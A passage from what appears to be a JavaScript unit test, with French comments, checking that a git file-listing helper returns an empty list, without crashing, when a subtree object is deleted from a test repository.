  const complet = nonKitFiles(racine, "HEAD~1", "HEAD", [".drwil/ia-first.json"]);
  assert.deepEqual(complet, [], "arbre listable : chemins de la couche");
  // Un sous-arbre manquant fait échouer `ls-tree -r` : la liste des fichiers est alors vide, jugée sans planter.
  const arbre = git(racine, "rev-parse", "HEAD:docs");
  rmSync(join(racine, ".git/objects", arbre.slice(0, 2), arbre.slice(2)), { force: true });
  assert.deepEqual(nonKitFiles(racine, "HEAD~1", "HEAD", [".drwil/ia-first.json"]), []);
});
